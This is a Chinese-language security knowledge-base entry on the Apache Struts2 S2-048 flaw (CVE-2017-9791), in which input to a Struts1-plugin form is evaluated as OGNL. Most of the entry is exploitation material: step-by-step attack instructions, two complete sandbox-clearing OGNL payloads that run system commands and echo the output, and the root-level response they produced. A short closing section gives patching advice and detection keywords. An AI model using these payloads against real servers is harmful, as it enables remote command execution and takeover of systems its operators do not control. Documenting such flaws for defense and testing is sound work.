---
id: web-java-framework-struts2-s2-048-struts1-plugin-actionmessage-ognl-rce
title: Struts2 S2-048（CVE-2017-9791）：Struts1 插件把用户输入经 ActionMessage 拼进 `%{...}` OGNL 求值 RCE（Struts1 Integration 新增 Gangster 表单）
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-s2-048-struts1-plugin-actionmessage-ognl
tags:
- java
- struts2
- ognl
- rce
- cve-2017-9791
- struts1-plugin
- actionmessage
cve:
- CVE-2017-9791
severity: critical
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
affected_versions: 2.3.x
verification:
  verified_by: V1341
  verified_at: '2026-12-17T02:07:48+08:00'
  notes: 已对照原文全文与图 04-07 核对：Struts1 Integration/editGangster.action、${3*4}→Gangster 12、两条回显 PoC、uid=0(root) 响应与截图一致；影响版本 2.3.x 见原文
url: /docs/web/java/framework/struts2/web-java-framework-struts2-s2-048-struts1-plugin-actionmessage-ognl-rce/
draft: false
kb_aliases:
- S2-048
- CVE-2017-9791
- Struts2 Struts1 插件 RCE
- ActionMessage OGNL
- Struts1 Integration 注入
- editGangster.action
---

## 一句话结论

Struts2 启用 Struts1 插件（struts2-struts1-plugin）时，Struts1 Integration 表单（如 `integration/editGangster.action` 的 Gangster Name）会把不可信输入经 ActionMessage 拼进消息文本，其中 `%{...}` 被 Struts2 的 OGNL 求值：填 `%{...}` 即可执行命令，结果在 `... added successfully` 页面回显（如 uid=0(root)）。

## 原理

- 漏洞成因（原文）：当使用了 Struts2 的 Struts1 插件时，可能导致不受信任的输入传入到 ActionMessage 类中导致命令执行。
- Struts2 消息渲染会对文本中的 `%{...}` 做 OGNL 求值；ActionMessage 中混入用户输入（Gangster Name 字段）后被拼进消息文本，于是 OGNL 被执行。
- 入口：Struts2 showcase 的 Integration → Struts 1 Integration 页面（`/integration/editGangster.action`），提交“新增 Gangster”表单。
- 原文验证：Gangster Name 填 `${3*4}` 时页面显示 `Gangster 12 added successfully`（说明表达式被求值）；换 OGNL 命令 payload 后页面显示 `Gangster uid=0(root) gid=0(root) groups=0(root) added successfully`。
- 两个回显 payload：一个用 `IOUtils.toString(Runtime.exec('id').getInputStream())` 直接返回字符串；另一个用 ProcessBuilder 并把输出 IO 拷贝到 response。
- 原文提示：payload 要在 Burp 里改包提交（直接在浏览器里填会 500）。
- 影响版本（原文）：2.3.x。

## 触发条件

- Struts2 2.3.x 且启用 Struts1 插件。
- 能触达把用户输入作为 ActionMessage 文本的页面（如 Struts2 showcase 的 Struts1 Integration 表单）。
- 输入中的 `%{...}` 不被过滤。

## 利用步骤

1. 找到 Struts1 插件页面（原文 `/showcase` → Integration → Struts 1 Integration 菜单）。
2. Gangster Name 填 `%{...}` OGNL 表达式（可用 `${3*4}` 先验证会显示 12）。
3. 换命令 payload（原文两种，见 PoC），在 Burp 中改包提交。
4. 页面回显命令结果（原文 uid=0(root)）。

## PoC

回显在正常页面里（原文）：

```text
%{(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#q=@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('id').getInputStream())).(#q)}
```

用 ProcessBuilder 输出到 response（原文）：

```text
%{(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}
```

原文请求形态：`POST /integration/editGangster.action`（Struts1 Integration 新增 Gangster 表单）的 Gangster Name 字段为上述 payload，响应 `uid=0(root) gid=0(root) groups=0(root)`。原文未在本库环境复跑。

## 变体与关联

- 同系列 OGNL 注入：[[web-java-framework-struts2-s2-045-content-type-ognl-rce]]、[[web-java-framework-struts2-s2-016-legacy-version-ognl-rce]]、[[web-java-framework-struts2-s2-053-freemarker-double-ognl-rce]]。
- 沙箱黑名单清理写法：[[web-java-framework-struts2-ognl-sandbox-excluded-classes-bypass]]。
- 边界：未启用 Struts1 插件、或版本超出 2.3.x 时不受影响；输入被严格过滤时不成立。

## 检测与防御

- 升级 Struts2 到修复 S2-048 的版本，或移除 struts2-struts1-plugin。
- 检测：请求参数中出现 `%{`、`OgnlContext`、`Runtime`、`ProcessBuilder`、`IOUtils`；Struts1 插件页面出现异常 OGNL 求值回显。
